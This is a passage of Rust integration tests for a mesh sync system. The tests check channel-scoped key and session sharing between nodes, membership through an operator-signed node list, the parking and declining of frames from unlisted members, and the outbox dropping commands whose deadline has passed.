    state::isolate();
    let a_id = Identity::from_seed(&[1u8; 32]);
    let b_id = Identity::from_seed(&[2u8; 32]);
    let hub = support::mesh::start_hub(&[
        (&a_id, &[MESH_CHANNEL, "personal", "work"][..]),
        (&b_id, &[MESH_CHANNEL, "personal"][..]),
    ])
    .await;
    let mesh_ring = Keyring::genesis(&a_id.x25519_public(), &DataKey::generate());
    let personal_ring = Keyring::genesis(&a_id.x25519_public(), &DataKey::generate());
    let work_ring = Keyring::genesis(&a_id.x25519_public(), &DataKey::generate());
    let b_mesh = mesh_ring.wrap_for(&a_id, &b_id.x25519_public()).unwrap();
    let b_personal = personal_ring
        .wrap_for(&a_id, &b_id.x25519_public())
        .unwrap();
    let a = node(
        1,
        "alpha",
        &hub,
        &[
            (MESH_CHANNEL, mesh_ring),
            ("personal", personal_ring),
            ("work", work_ring),
        ],
    );
    let b = node(
        2,
        "beta",
        &hub,
        &[(MESH_CHANNEL, b_mesh), ("personal", b_personal)],
    );
    a.client.refresh_members().await.unwrap();
    b.client.refresh_members().await.unwrap();
    // `work` pushes to no device; B, without its bindings, learns that too.
    let ring = a.store.channel_get("work").unwrap().unwrap().keyring;
    a.store
        .channel_put("work", &ring, r#"{"notify":{"enabled":false}}"#)
        .unwrap();

    // A session on `work`: on the channel, and a copy on `@mesh` for B.
    let row = support::rows::session_row("w1", &a.id.node_id(), "work");
    a.store.insert_session(&row).unwrap();
    a.client.on_frame(&Frame::Session(Box::new(row)));
    assert_eq!(a.client.snapshot().queued, 2);
    // One on `personal`, which B holds: no copy.
    let row = support::rows::session_row("p1", &a.id.node_id(), "personal");
    a.store.insert_session(&row).unwrap();
    a.client.on_frame(&Frame::Session(Box::new(row)));
    assert_eq!(a.client.snapshot().queued, 3);
    a.client.drain_once().await.unwrap();

    b.client.pull_once().await.unwrap();
    let shown = b
        .store
        .get_session("w1")
        .unwrap()
        .expect("B shows work's session");
    assert_eq!(shown.channel, "work");
    assert_eq!(shown.node_id, a.id.node_id());
    assert!(!tracon::notify::channel_pushes(&b.store, "work"));
    assert!(b.store.get_session("p1").unwrap().is_some());
    // B holds no key, record or credential of `work`.
    assert!(b.store.channel_get("work").unwrap().is_none());
    assert!(b.store.setting_records_in("work").unwrap().is_empty());
    assert!(b.store.repo_records().unwrap().is_empty());

    // A copy for a channel the receiver holds is ignored there.
    let forged = Payload::Shown {
        channel: "personal".into(),
        payload: Box::new(Payload::Session(json!(support::rows::session_row(
            "p2",
            &a.id.node_id(),
            "personal"
        )))),
        notify: None,
    };
    a.client.enqueue(MESH_CHANNEL, None, &forged).unwrap();
    // And one that carries what is never shown is dropped.
    let secret = Payload::Shown {
        channel: "work".into(),
        payload: Box::new(Payload::SettingRecords { records: vec![] }),
        notify: None,
    };
    a.client.enqueue(MESH_CHANNEL, None, &secret).unwrap();
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert!(b.store.get_session("p2").unwrap().is_none());
}

/// Who is in the mesh is its node list, signed by the operator key: the
/// node that holds the key signs the members it holds, every member keeps
/// the list, and a node takes no frame from a member the list leaves out
/// (it parks it, and opens it once a list names the sender again) and
/// grants such a member no channel. A node without the key signs no list.
#[tokio::test]
async fn the_signed_node_list_decides_whose_frames_are_taken() {
    use tracon::node_list;
    use tracon::policy::bundle;
    state::isolate();
    let (a, b) = pair().await;
    let (signing, _) = bundle::generate_key();
    bundle::write_key(&signing).unwrap();
    a.client.refresh_members().await.unwrap();
    let (a_id, b_id) = (a.id.node_id(), b.id.node_id());

    // A holds the key: the members it holds become the list.
    a.client.repo_tick_at(now_ms());
    let list = node_list::listed(&a.store).expect("A signs the node list");
    assert!(list.contains(&a_id) && list.contains(&b_id), "{list:?}");
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert_eq!(node_list::listed(&b.store), Some(list));

    // Removed from the list: A parks B's frames and grants it no channel.
    node_list::remove(a.client.config(), &a.store, &a_id, &b_id)
        .unwrap()
        .expect("signed without B");
    assert!(!node_list::admits(&a.store, &b_id));
    b.client
        .enqueue(
            "personal",
            None,
            &Payload::SettingRecords { records: vec![] },
        )
        .unwrap();
    b.client.drain_once().await.unwrap();
    a.client.pull_once().await.unwrap();
    assert_eq!(a.store.held_len().unwrap(), 1, "B's frame is parked");
    let refusal = a.client.snapshot().last_refusal.unwrap_or_default();
    assert!(refusal.contains("node list"), "{refusal}");
    a.client.refresh_members().await.unwrap();
    assert!(a.store.node_channels(&b_id).unwrap().is_empty());

    // Named again: the parked frame is opened, and B holds its channels.
    node_list::add(a.client.config(), &a.store, &a_id, &b_id)
        .unwrap()
        .expect("signed with B");
    a.client.apply_held("personal");
    assert_eq!(a.store.held_len().unwrap(), 0);
    a.client.refresh_members().await.unwrap();
    assert!(!a.store.node_channels(&b_id).unwrap().is_empty());

    // A node without the key changes no one's membership.
    bundle::drop_key().unwrap();
    let refused = node_list::add(b.client.config(), &b.store, &b_id, &"c".repeat(64));
    assert!(refused.unwrap_err().contains("operator key"));
    bundle::write_key(&signing).unwrap();
}

/// A hub member the signed node list leaves out is one card for the mesh
/// (#1658): the key holder raises it on `@mesh` with what can be checked
/// (its binding, the frames held from it, the hub's word), every member
/// mirrors it, and declining it signs a record that discards what is held
/// from it and keeps it from being raised again.
#[tokio::test]
async fn an_unlisted_member_is_a_card_for_the_mesh_until_declined() {
    use tracon::mesh_cards::UNLISTED_MEMBER_TOOL;
    use tracon::policy::bundle;
    use tracon::{node_list, unlisted_members};
    state::isolate();
    let (a, b) = pair().await;
    let (signing, _) = bundle::generate_key();
    bundle::write_key(&signing).unwrap();
    a.client.refresh_members().await.unwrap();
    let (a_id, b_id) = (a.id.node_id(), b.id.node_id());
    a.client.repo_tick_at(now_ms());
    assert!(node_list::listed(&a.store).is_some());
    assert!(unlisted_members::raiser(a.client.config(), &a.store, &a_id));

    // B leaves the list and sends a frame, which A parks.
    node_list::remove(a.client.config(), &a.store, &a_id, &b_id)
        .unwrap()
        .expect("signed without B");
    b.client
        .enqueue(
            "personal",
            None,
            &Payload::SettingRecords { records: vec![] },
        )
        .unwrap();
    b.client.drain_once().await.unwrap();
    a.client.pull_once().await.unwrap();
    assert_eq!(a.store.held_len().unwrap(), 1);

    // The next directory refresh raises one card, on `@mesh`.
    a.client.refresh_members().await.unwrap();
    let cards = a
        .store
        .pending_approvals_of_tool(MESH_CHANNEL, UNLISTED_MEMBER_TOOL)
        .unwrap();
    assert_eq!(cards.len(), 1, "{cards:?}");
    let card = &cards[0];
    let args: serde_json::Value = serde_json::from_str(&card.arguments).unwrap();
    assert_eq!(args["node_id"], b_id);
    assert_eq!(args["binding"], "valid");
    assert_eq!(args["held"]["count"], 1);
    // The test hub's own admission, as the hub records it.
    assert_eq!(args["hub"]["admitted_by"], "test", "{args}");
    assert_eq!(args["removable"], false);
    // Raised once, however often the directory is read.
    a.client.refresh_members().await.unwrap();
    assert_eq!(
        a.store
            .pending_approvals_of_tool(MESH_CHANNEL, UNLISTED_MEMBER_TOOL)
            .unwrap()
            .len(),
        1
    );

    // Every member mirrors it, so it waits there too. (The bus taps the
    // queue into the mesh once the client runs; here it is handed over.)
    a.client.on_frame(&tracon::stream::Frame::Queue {
        waiting: a.store.open_permission_views().unwrap(),
    });
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    let mirrored = b
        .store
        .get_permission(&card.id)
        .unwrap()
        .expect("mirrored on B");
    assert_eq!(mirrored.node_id, a_id);

    // Declined: the record is signed, B's parked frame is discarded, the
    // card leaves, and none is raised for B as the hub records it now.
    let entry = unlisted_members::entry(&a.store, &b_id).expect("the hub's entry is kept");
    unlisted_members::decline(&a.store, &entry).unwrap();
    assert!(unlisted_members::sender_declined(&a.store, &b_id));
    a.client
        .after_membership_record(unlisted_members::DECLINED_KEY);
    assert_eq!(a.store.held_len().unwrap(), 0);
    a.client.refresh_members().await.unwrap();
    assert!(a
        .store
        .pending_approvals_of_tool(MESH_CHANNEL, UNLISTED_MEMBER_TOOL)
        .unwrap()
        .is_empty());
    let withdrawn = a.store.get_approval(&card.id).unwrap().unwrap();
    assert_eq!(withdrawn.state, "withdrawn");

    // A declined member's frames are dropped, not parked.
    b.client
        .enqueue(
            "personal",
            None,
            &Payload::SettingRecords { records: vec![] },
        )
        .unwrap();
    b.client.drain_once().await.unwrap();
    a.client.pull_once().await.unwrap();
    assert_eq!(a.store.held_len().unwrap(), 0);
}

/// A command whose deadline passed while it sat in the outbox is dropped
/// unsent, so its owner never refuses it as expired. One with no deadline,
/// one whose deadline is still ahead, and rows queued before the column
/// existed are all still delivered (#1412).
#[tokio::test]
async fn the_outbox_drops_a_command_whose_deadline_passed() {
    state::isolate();
    let (a, b) = pair().await;
    a.client.refresh_members().await.unwrap();
    let bi = b.id.node_id();
    let prompt = |text: &str| proto::frame::Command::Prompt {
        session_id: "s1".into(),
        text: text.into(),
    };
    let short = std::time::Duration::from_millis(20);
    // Nobody drains while these wait, so each times out here and stays queued.
    let expired = a
        .client
        .command_until(&bi, prompt("moot"), short, Some(now_ms() - 60_000))
        .await;
    assert!(expired.is_err(), "{expired:?}");
    let ahead = a
        .client
        .command_until(&bi, prompt("in time"), short, Some(now_ms() + 600_000))
        .await;
    assert!(ahead.is_err(), "{ahead:?}");
    a.client.send_command(&bi, prompt("wait for me")).unwrap();
    // A row from before the migration: no expiry, so it waits as before.
    let plain =
        serde_json::from_str::<serde_json::Value>(&a.store.outbox_peek(1).unwrap()[0].2).unwrap();
    a.store
        .outbox_push(MESH_CHANNEL, &plain.to_string())
        .unwrap();
    assert_eq!(a.client.snapshot().queued, 4);
    assert_eq!(a.client.drain_once().await.unwrap(), 3);
    assert_eq!(a.client.snapshot().queued, 0);
}
